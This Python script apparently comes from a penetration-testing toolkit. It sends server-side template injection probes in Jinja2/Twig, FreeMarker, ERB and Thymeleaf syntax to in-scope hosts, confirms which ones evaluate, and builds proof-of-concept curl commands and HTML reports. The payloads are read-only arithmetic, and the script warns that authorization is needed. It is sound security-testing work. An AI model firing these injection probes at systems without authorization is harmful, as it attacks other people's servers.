#!/usr/bin/env python3
"""verify/ssti.py -- server-side template injection verification against an
UNDERTOW engagement's own recon output.

    python3 verify/ssti.py <engagement_folder> [--timeout 10] [--delay 0.2]
                           [--max-candidates 150] [--no-browser]

Same explicitly-invoked, scope-gated pattern as verify/xss.py, sqli.py,
lfi.py and ssrf.py (see verify/common.py's docstring and CLAUDE.md's
"verify/" section). It sends real template-expression payloads at in-scope
hosts -- confirm the engagement's authorization covers active exploitation
testing first.

Methodology, per scope-gated (url, param) candidate:

  1. Control request: the parameter gets a benign random string. Its
     response is the "no hit" baseline -- an arithmetic result already
     present there is never treated as an evaluation.

  2. Engine-syntax evaluation canaries, one syntax at a time (read-only):
       {{A*B}}      Jinja2/Twig
       ${A*B}       FreeMarker / Expression Language
       <%= A*B %>   ERB / EJS
       #{A*B}       Ruby interpolation / Thymeleaf
     A and B are fresh random two-digit numbers per probe, and the expected
     product must appear as a standalone number in the response -- never a
     reflection of the payload itself, never an error string.

  3. CONFIRMED only when TWO independent random arithmetic expressions in
     the same syntax both evaluate (catches coincidence; a page that merely
     happens to contain one number can't pass). Jinja2/Twig confirmations
     additionally send {{7*'7'}} -- 7777777 identifies Python/Jinja2 string-
     multiply semantics (Twig would give 49).

  4. Synthetic `=FUZZ` placeholder params (Stage 6b's gf-triage URLs) are
     dropped from the probe request: they are our own scaffolding, not real
     app input (e.g. a `template=FUZZ` placeholder would suppress the
     `{{name}}` substitution path being tested).

Output: Loot/verification/ssti/ssti_verification.txt + .json + an overview
all_findings.html (screenshots embedded, parameter, one-click PoC URL), plus
one folder per confirmed finding under Loot/verification/ssti/ with its own
poc.html + screenshot.png.
"""
from __future__ import annotations

import argparse
import base64
import html
import json
import random
import re
import shlex
import sys
import time
from pathlib import Path
from urllib.parse import parse_qsl, quote, urlsplit, urlunsplit

import requests

sys.path.insert(0, str(Path(__file__).resolve().parent))
import common  # noqa: E402


# --------------------------------------------------------------- engine matrix

# (id, label, payload builder) -- the four canonical SSTI syntax probes.
SSTI_PROBES = (
    ("jinja_twig", "Jinja2/Twig", lambda a, b: "{{" + f"{a}*{b}" + "}}"),
    ("freemarker_el", "FreeMarker/EL", lambda a, b: "${" + f"{a}*{b}" + "}"),
    ("erb_ejs", "ERB/EJS", lambda a, b: "<%= " + f"{a}*{b}" + " %>"),
    ("ruby_thymeleaf", "Ruby/Thymeleaf", lambda a, b: "#{" + f"{a}*{b}" + "}"),
)


def _pick_pair() -> tuple[int, int]:
    a = random.randint(21, 97)
    b = random.randint(21, 97)
    return a, b


def _eval_present(text: str, value: int) -> bool:
    """Standalone-number match: the evaluated result as its own token, not a
    substring inside a longer number or the payload echo."""
    return re.search(rf"(?<!\d){value}(?!\d)", text or "") is not None


def probe_url(cand: "common.Candidate", value: str) -> str:
    """cand.url with `cand.param` set to `value`, dropping other params whose
    value is the synthetic "FUZZ" placeholder (Stage 6b's gf triage, not real
    app input) -- e.g. a template=FUZZ placeholder would otherwise suppress
    the default-template path a name-parameter probe depends on."""
    parts = urlsplit(cand.url)
    pairs = parse_qsl(parts.query, keep_blank_values=True)
    rendered: list[str] = []
    replaced = False
    for k, v in pairs:
        if k == cand.param and not replaced:
            rendered.append(f"{quote(k)}={quote(value, safe='')}")
            replaced = True
        elif k == cand.param:
            continue
        elif v == "FUZZ":
            continue
        else:
            rendered.append(f"{quote(k)}={quote(v, safe='')}")
    if not replaced:
        rendered.append(f"{quote(cand.param)}={quote(value, safe='')}")
    return urlunsplit(parts._replace(query="&".join(rendered)))


def send_probe(session, cand: "common.Candidate", hosts: set[str], value: str,
               timeout: float):
    url = probe_url(cand, value)
    if not common.is_inscope_url(url, hosts):
        return None, "off-scope probe URL"
    try:
        if cand.method == "POST":
            data: dict[str, str] = {}
            for k, v in parse_qsl(urlsplit(cand.url).query, keep_blank_values=True):
                if k == cand.param:
                    data[k] = value
                elif v != "FUZZ":
                    data[k] = v
            if cand.param not in data:
                data[cand.param] = value
            resp = session.post(cand.url.split("?", 1)[0], data=data,
                                timeout=timeout, allow_redirects=True)
        else:
            resp = common.get_inscope(session, url, hosts, timeout=timeout)
    except (requests.exceptions.RequestException, ValueError) as exc:
        return None, str(exc)
    return {"url": url, "status": resp.status_code, "text": resp.text,
            "length": len(resp.content)}, None


def build_poc_curl(cand: "common.Candidate", value: str, probe: str) -> str:
    if cand.method == "POST":
        base = cand.url.split("?", 1)[0]
        return (f"curl -sk -X POST --data-urlencode "
                f"{shlex.quote(f'{cand.param}={value}')} {shlex.quote(base)}")
    return f"curl -sk {shlex.quote(probe)}"


def run_candidate(session, cand: "common.Candidate", hosts: set[str],
                  timeout: float, delay: float) -> dict:
    control_value = "utw-ssti-ctl-" + "".join(
        random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=8))
    time.sleep(delay)
    ctrl, err = send_probe(session, cand, hosts, control_value, timeout)
    if err or ctrl is None:
        return {"error": err or "no control response", "attempts": []}
    control_text = ctrl["text"]
    attempts: list[dict] = [{
        "variant": "control", "payload": control_value,
        "status": ctrl["status"], "length": ctrl["length"],
    }]

    for engine_id, label, build in SSTI_PROBES:
        a, b = _pick_pair()
        expected = a * b
        payload = build(a, b)
        time.sleep(delay)
        res, err = send_probe(session, cand, hosts, payload, timeout)
        if err or res is None:
            attempts.append({"variant": engine_id, "payload": payload,
                             "error": err or "no response"})
            continue
        matched = _eval_present(res["text"], expected) and not _eval_present(control_text, expected)
        rec = {"variant": engine_id, "label": label, "payload": payload,
               "expected": expected, "status": res["status"],
               "length": res["length"], "evaluated": matched}
        attempts.append(rec)
        if not matched:
            continue
        # Confirmation: a second, independent arithmetic expression in the
        # same syntax must evaluate too (an accidental match can't pass both).
        c, d = _pick_pair()
        expected2 = c * d
        payload2 = build(c, d)
        time.sleep(delay)
        res2, err2 = send_probe(session, cand, hosts, payload2, timeout)
        if err2 or res2 is None:
            continue
        if not (_eval_present(res2["text"], expected2)
                and not _eval_present(control_text, expected2)):
            continue
        rec["reproduced"] = True
        rec["second_payload"] = payload2
        rec["second_expected"] = expected2
        engine_hint = label
        if engine_id == "jinja_twig":
            fp_payload = "{{7*'7'}}"
            time.sleep(delay)
            fp_res, fp_err = send_probe(session, cand, hosts, fp_payload, timeout)
            if (fp_err is None and fp_res is not None
                    and "7777777" in fp_res["text"] and "7777777" not in control_text):
                engine_hint = "Jinja2 (Python string-multiply semantics)"
                rec["fingerprint"] = f"{fp_payload} -> 7777777"
        return {
            "confirmed": True, "verdict": "confirmed_ssti",
            "variant": engine_id, "engine": engine_hint,
            "payload": payload, "expected": expected,
            "second_payload": payload2, "second_expected": expected2,
            "probe_url": res["url"], "attempts": attempts,
        }
    return {"confirmed": False, "verdict": "no_signal", "attempts": attempts}


# --------------------------------------------------------------- PoC documents

def build_poc_html(cand: "common.Candidate", row: dict, poc_url: str) -> str:
    host = urlsplit(cand.url).hostname or cand.url
    esc_param = html.escape(cand.param)
    esc_url = html.escape(cand.url)
    esc_curl = html.escape(row["poc_curl"])
    esc_payload = html.escape(row["evidence_payload"])
    esc_engine = html.escape(row.get("engine") or "template engine")
    esc_expected = html.escape(str(row.get("expected_result") or ""))
    description = (
        f"The <code>{esc_param}</code> parameter ({cand.method}) at {esc_url} is evaluated as a "
        f"server-side template: the payload <code>{esc_payload}</code> returned the "
        f"computed result <code>{esc_expected}</code>, confirmed by two independent random "
        f"arithmetic expressions in the same syntax both evaluating. Engine hint: "
        f"<code>{esc_engine}</code>."
    )
    impact = (
        "Server-side template injection lets an attacker run template expressions on the "
        "server. Depending on the engine this ranges from configuration/secrets disclosure to "
        "arbitrary code execution (e.g. Jinja2's <code>__globals__</code>/<code>os</code> "
        "chain). Payloads sent to produce this PoC only evaluate arithmetic (read-only); "
        "further exploitation was not attempted and should proceed only under this "
        "engagement's written authorization."
    )
    poc_block = (
        f"<pre><code>{esc_curl}</code></pre>"
        f"<p>Evaluated result: <code>{esc_expected}</code> (from <code>{esc_payload}</code>)</p>"
    )
    steps = [
        "Run the PoC command above from a terminal with network access to the target "
        "(reproduces the confirming request standalone).",
        "Compare the response against a baseline request using the parameter's original value.",
        f"Observe the arithmetic result <code>{esc_expected}</code> in the response where the "
        f"template expression <code>{esc_payload}</code> was supplied.",
    ]
    environment = [
        "curl (or any HTTP client)",
        f"Target: {html.escape(host)}",
        f"Engine hint: {esc_engine}",
    ]
    evidence_block = ""
    if row.get("screenshot"):
        evidence_block = (
            '<div class="evidence"><h3>Evidence</h3>'
            "<p>Screenshot of the server's response to the PoC request:</p>"
            '<img src="screenshot.png" alt="SSTI PoC response screenshot"></div>'
        )
    return common.render_poc_html(
        title=f"SSTI PoC - {host}",
        vuln_type="Server-Side Template Injection (SSTI)",
        target=host, source=cand.source, method=cand.method, param=cand.param,
        severity="High", description=description, impact=impact,
        poc_block=poc_block, steps=steps, environment=environment,
        evidence_block=evidence_block,
    )


ALL_FINDINGS_CSS = """
:root{color-scheme:light;--bg:#f9f9f7;--surface:#fcfcfb;--text:#0b0b0b;
  --muted:#898781;--border:rgba(11,11,11,.1);--accent:#2a78d6;
  --crit:#d03b3b;--warn:#fab219;--good:#0ca30c}
@media(prefers-color-scheme:dark){:root{color-scheme:dark;--bg:#0d0d0d;
  --surface:#1a1a19;--text:#fff;--muted:#898781;--border:rgba(255,255,255,.1)}}
*{box-sizing:border-box}body{margin:0;background:var(--bg);color:var(--text);
  font-family:system-ui,-apple-system,"Segoe UI",sans-serif;font-size:14px;line-height:1.5}
header{background:var(--surface);border-bottom:1px solid var(--border);
  padding:18px 28px}h1{margin:0;font-size:18px;letter-spacing:.04em}
header .sub{color:var(--muted);font-size:12px;margin-top:2px}
main{max-width:1000px;margin:0 auto;padding:20px 24px 60px}
.stats{color:var(--muted);font-size:12px;margin-bottom:14px}
.card{background:var(--surface);border:1px solid var(--border);border-radius:8px;
  padding:16px 18px;margin-bottom:14px}
.head{display:flex;gap:8px;align-items:center;flex-wrap:wrap;margin-bottom:6px}
.title{font-weight:650;font-size:14px;word-break:break-all;margin:4px 0 2px}
.meta{color:var(--muted);font-size:12px;margin-bottom:6px}
code{background:var(--bg);padding:1px 6px;border-radius:4px;font-size:12px}
.badge{display:inline-flex;padding:2px 8px;border-radius:4px;font-size:10.5px;
  font-weight:700;text-transform:uppercase;background:rgba(12,163,12,.14);color:var(--good)}
.badge.ev{background:rgba(42,120,214,.14);color:var(--accent)}
.payload{background:var(--bg);border:1px solid var(--border);border-radius:6px;
  padding:8px 10px;font-size:12px;overflow-x:auto;white-space:pre-wrap;
  word-break:break-all;margin:6px 0}
.actions{display:flex;gap:8px;flex-wrap:wrap;margin:8px 0}
.btn{display:inline-block;padding:6px 12px;border-radius:6px;border:1px solid var(--border);
  text-decoration:none;color:var(--text);font-size:12.5px}
.btn.primary{background:var(--accent);border-color:var(--accent);color:#fff;font-weight:600}
img.shot{display:block;max-width:100%;border:1px solid var(--border);border-radius:6px;margin-top:8px}
.empty{color:var(--muted);font-style:italic}
"""


def build_all_findings_html(root: Path, rows: list[dict]) -> str:
    confirmed = [r for r in rows if r.get("confirmed")]
    cards: list[str] = []
    for r in confirmed:
        shot = ""
        if r.get("screenshot"):
            p = root / r["screenshot"]
            try:
                data = base64.b64encode(p.read_bytes()).decode("ascii")
                shot = f'<img class="shot" src="data:image/png;base64,{data}" alt="screenshot">'
            except OSError:
                pass
        actions = []
        if r.get("poc_url"):
            actions.append(
                f'<a class="btn primary" href="{html.escape(r["poc_url"], quote=True)}" '
                f'target="_blank" rel="noopener">Open PoC URL &rarr;</a>')
        if r.get("poc_html"):
            parts = str(r["poc_html"]).replace("\\", "/").split("/")
            rel = "/".join(parts[-2:]) if len(parts) >= 2 else parts[-1]
            actions.append(f'<a class="btn" href="{html.escape(rel, quote=True)}">PoC page</a>')
        engine = html.escape(str(r.get("engine") or ""))
        ev = html.escape(str(r.get("evidence_name") or ""))
        cards.append(f"""
  <div class="card">
    <div class="head">
      <span class="badge">confirmed</span>
      <span class="badge ev">{engine}</span>
    </div>
    <div class="title">{html.escape(r.get("method", ""))} {html.escape(r.get("url", ""))}</div>
    <div class="meta">parameter <code>{html.escape(str(r.get("param", "")))}</code>
      &middot; source {html.escape(str(r.get("source", "")))} &middot; variant {ev}</div>
    <div class="payload"><code>{html.escape(str(r.get("evidence_payload") or ""))}</code>
      &rarr; <code>{html.escape(str(r.get("expected_result") or ""))}</code></div>
    <div class="payload"><code>{html.escape(str(r.get("poc_curl") or ""))}</code></div>
    <div class="actions">{"".join(actions)}</div>
    {shot}
  </div>""")
    body = "".join(cards) if cards else '<div class="empty">no confirmed SSTI findings</div>'
    return f"""<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>UNDERTOW — confirmed SSTI findings</title>
<style>{ALL_FINDINGS_CSS}</style></head>
<body>
<header><h1>UNDERTOW — confirmed SSTI findings</h1>
<div class="sub">{html.escape(str(root))}</div></header>
<main>
<div class="stats">{len(confirmed)} confirmed finding(s) of {len(rows)} candidate(s) tested</div>
{body}
</main></body></html>
"""


def _safe_text(s: str) -> str:
    return "".join(c if c in ("\n", "\t") or ord(c) >= 32 else f"\\x{ord(c):02x}" for c in s)


# --------------------------------------------------------------- main

def main() -> int:
    ap = argparse.ArgumentParser(prog="verify/ssti.py", description=__doc__.splitlines()[0])
    ap.add_argument("engagement_folder")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--delay", type=float, default=0.2)
    ap.add_argument("--max-candidates", type=int, default=150)
    ap.add_argument("--no-browser", action="store_true",
                    help="skip the response screenshot capture")
    args = ap.parse_args()

    root = Path(args.engagement_folder).resolve()
    if not root.is_dir():
        print(f"error: {root} is not a directory", file=sys.stderr)
        return 1

    print("[!] verify/ssti.py sends live template-expression payloads at in-scope hosts.")
    print("[!] Confirm this engagement's authorization covers active exploitation")
    print("[!] testing, not just recon, before continuing.\n")

    hosts = common.inscope_hosts(root)
    candidates = common.load_candidates(root, "ssti", hosts)
    if not candidates:
        print("no SSTI candidates found (checked Loot/vuln_candidates/ssti.txt, "
              "Loot/x8.txt / Loot/arjun.txt, Loot/params.txt) -- nothing to verify.")
        return 0
    if len(candidates) > args.max_candidates:
        print(f"[*] {len(candidates)} candidates found, capping at --max-candidates "
              f"{args.max_candidates}")
        candidates = candidates[: args.max_candidates]
    else:
        print(f"[*] {len(candidates)} candidates to test")

    browser_ok = not args.no_browser and common.browser_available()
    if not browser_ok and not args.no_browser:
        print("[*] no chromium+chromedriver found -- confirmed findings get a PoC curl + poc.html, "
              "no screenshot")

    session = common.build_session()
    report_rows: list[dict] = []
    finding_index = 0

    for i, cand in enumerate(candidates, 1):
        print(f"[{i}/{len(candidates)}] {cand.method} {cand.url[:110]} param={cand.param} "
              f"(source: {cand.source})")
        try:
            result = run_candidate(session, cand, hosts, args.timeout, args.delay)
        except Exception as exc:  # noqa: BLE001 -- one bad target must cost one row
            result = {"error": f"{type(exc).__name__}: {exc}", "attempts": []}
        base_row = {
            "url": cand.url, "param": cand.param, "method": cand.method,
            "source": cand.source, "confirmed": False, "verdict": None,
            "technique": "ssti_eval", "engine": None,
            "evidence_name": None, "evidence_payload": None,
            "expected_result": None, "poc_curl": None, "poc_url": None,
            "screenshot": None, "poc_html": None,
        }
        if "error" in result and result.get("error"):
            base_row.update(verdict="request_error", error=result["error"])
            print(f"    -> request error: {result['error']}")
            report_rows.append(base_row)
            continue
        if result.get("confirmed"):
            finding_index += 1
            host = urlsplit(cand.url).hostname or cand.url
            finding_dir = common.finding_folder(root, "ssti", finding_index,
                                                host, cand.param)
            probe_url = result["probe_url"]
            poc_curl = build_poc_curl(cand, result["payload"], probe_url)
            base_row.update(
                confirmed=True, verdict="confirmed_ssti",
                engine=result["engine"],
                evidence_name=result["variant"],
                evidence_payload=result["payload"],
                expected_result=result["expected"],
                second_payload=result.get("second_payload"),
                second_expected=result.get("second_expected"),
                poc_curl=poc_curl, poc_url=probe_url,
                attempts=result.get("attempts", []),
            )
            print(f"    -> CONFIRMED ({result['variant']}, engine: {result['engine']}): "
                  f"{result['payload']} -> {result['expected']} (second: "
                  f"{result.get('second_payload')} -> {result.get('second_expected')})")
            print(f"       PoC: {poc_curl}")
            if browser_ok and cand.method == "GET":
                time.sleep(args.delay)
                png_path = finding_dir / "screenshot.png"
                sres = common.browser_screenshot(probe_url, png_path, args.timeout)
                if sres.get("saved"):
                    base_row["screenshot"] = str(png_path.relative_to(root)).replace("\\", "/")
                    print("       screenshot saved")
                elif sres.get("error"):
                    print(f"       screenshot capture error: {sres['error']}")
            poc_html_path = finding_dir / "poc.html"
            poc_html_path.write_text(build_poc_html(cand, base_row, probe_url),
                                     encoding="utf-8")
            base_row["poc_html"] = str(poc_html_path.relative_to(root)).replace("\\", "/")
            print(f"       PoC page: {base_row['poc_html']}")
        else:
            base_row.update(verdict=result.get("verdict") or "no_signal",
                            attempts=result.get("attempts", []))
            print(f"    -> verdict: {base_row['verdict']}")
        report_rows.append(base_row)

    out_dir = root / "Loot" / "verification" / "ssti"
    out_dir.mkdir(parents=True, exist_ok=True)
    out_json = out_dir / "ssti_verification.json"
    out_txt = out_dir / "ssti_verification.txt"
    all_html = out_dir / "all_findings.html"
    out_json.write_text(json.dumps(report_rows, indent=2), encoding="utf-8")
    all_html.write_text(build_all_findings_html(root, report_rows), encoding="utf-8")

    lines = [
        "UNDERTOW verify/ssti.py -- active SSTI verification",
        f"engagement: {root}",
        f"candidates tested: {len(report_rows)}",
        "",
        "Verdicts: confirmed_ssti (two independent random arithmetic expressions in the "
        "same engine syntax both evaluated to the expected result, absent from the benign "
        "control response) | no_signal | request_error.",
        "Engine syntaxes: Jinja2/Twig ({{A*B}}), FreeMarker/EL (${A*B}), ERB/EJS "
        "(<%= A*B %>), Ruby/Thymeleaf (#{A*B}); Jinja2/Twig confirmations also probe "
        "{{7*'7'}} -> 7777777 to fingerprint Python/Jinja2 semantics.",
        "=" * 70,
        "",
    ]
    for row in report_rows:
        lines.append(f"URL: {row['url']}")
        lines.append(f"  param={row['param']} method={row['method']} source={row['source']}")
        if row.get("error"):
            lines.append(f"  ERROR: {_safe_text(row['error'])}")
            lines.append("")
            continue
        lines.append(f"  verdict: {row['verdict']}")
        if row.get("confirmed"):
            lines.append(f"  CONFIRMED (variant: {row['evidence_name']}, engine: {row['engine']}): "
                         f"{_safe_text(row['evidence_payload'])} -> {row['expected_result']}")
            lines.append(f"  second expression: {_safe_text(str(row.get('second_payload')))} -> "
                         f"{row.get('second_expected')}")
            lines.append(f"  PoC: {row['poc_curl']}")
            if row.get("poc_url"):
                lines.append(f"  one-click PoC URL: {row['poc_url']}")
            if row.get("screenshot"):
                lines.append(f"  screenshot: {row['screenshot']}")
            if row.get("poc_html"):
                lines.append(f"  standalone PoC page: {row['poc_html']}")
        for a in row.get("attempts", []):
            if "error" in a:
                lines.append(f"    [{a['variant']}] request error: {_safe_text(a['error'])}")
                continue
            lines.append(f"    [{a['variant']}] payload={_safe_text(str(a.get('payload', '')))} "
                         f"status={a.get('status')} len={a.get('length')} "
                         f"evaluated={a.get('evaluated')}"
                         + (" REPRODUCED" if a.get("reproduced") else ""))
        lines.append("")

    out_txt.write_text("\n".join(lines), encoding="utf-8")
    print(f"\nwrote {out_txt}")
    print(f"wrote {out_json}")
    print(f"wrote {all_html}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
